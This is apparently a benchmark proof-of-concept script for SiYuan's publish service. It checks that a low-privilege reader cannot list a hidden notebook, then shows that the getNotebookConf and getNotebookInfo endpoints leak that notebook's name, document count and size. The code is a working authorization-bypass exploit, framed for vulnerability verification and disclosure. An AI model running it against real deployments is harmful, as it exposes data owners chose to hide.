#!/usr/bin/env python3
"""SiYuan v3.7.4-alpha.1 publish service: reader learns a notebook hidden from publish
(publish access visible=false) via /api/notebook/getNotebookConf and /api/notebook/getNotebookInfo.
The reader cannot create notebooks, so the data comes from the bench's first-run setup
(setup_site.py): reader account + hidden notebook whose id is in /tmp/hidden-notebook-id.txt."""
import base64, json, sys, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:6808').rstrip('/')
USER, PW = 'reader', 'Local-test-only-0001!'
try:
    HID = (sys.argv[2] if len(sys.argv) > 2 else open('/tmp/hidden-notebook-id.txt').read()).strip()
except OSError:
    print('cannot read hidden notebook id'); sys.exit(1)

def post(path, body, auth=True):
    h = {'Content-Type': 'application/json'}
    if auth:
        h['Authorization'] = 'Basic ' + base64.b64encode(f'{USER}:{PW}'.encode()).decode()
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, json.loads(r.read() or b'null')
    except urllib.error.HTTPError as e:
        return e.code, None

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

# Control 1: not signed in -> 401
st, _ = post('/api/notebook/lsNotebooks', {}, auth=False)
if st != 401: fail(f'unauthenticated request not rejected ({st})')
# Control 2: as reader, the notebook list hides the invisible notebook (rule holds)
st, out = post('/api/notebook/lsNotebooks', {})
if st != 200 or out.get('code') != 0: fail(f'reader lsNotebooks failed {st} {out}')
listed = {n['id']: n['name'] for n in out['data']['notebooks']}
print('control: reader lsNotebooks ->', listed)
if HID in listed: fail('hidden notebook is listed; publish visibility not in effect')
if not listed: fail('no published notebook visible; setup missing')
# Control 3: doc tree of hidden notebook is empty for the reader
st, out = post('/api/filetree/listDocsByPath', {'notebook': HID, 'path': '/'})
print('control: reader listDocsByPath(hidden) ->', out and out.get('data'))

# Gap: same reader, same notebook id, other endpoints
leaked = []
st, out = post('/api/notebook/getNotebookConf', {'notebook': HID})
print('gap: getNotebookConf ->', json.dumps(out)[:400])
if st == 200 and out and out.get('code') == 0 and (out['data'] or {}).get('name'):
    leaked.append(('getNotebookConf', out['data']['name']))
st, out = post('/api/notebook/getNotebookInfo', {'notebook': HID})
print('gap: getNotebookInfo ->', json.dumps(out)[:400])
if st == 200 and out and out.get('code') == 0 and ((out['data'] or {}).get('boxInfo') or {}).get('name'):
    bi = out['data']['boxInfo']
    leaked.append(('getNotebookInfo', f"{bi['name']} (docCount={bi.get('docCount')}, size={bi.get('size')})"))

if not leaked: fail('hidden notebook name not disclosed')
for ep, v in leaked:
    print(f'LEAK via {ep}: hidden notebook {HID} -> {v}')
print('PROOF: OK')
sys.exit(0)
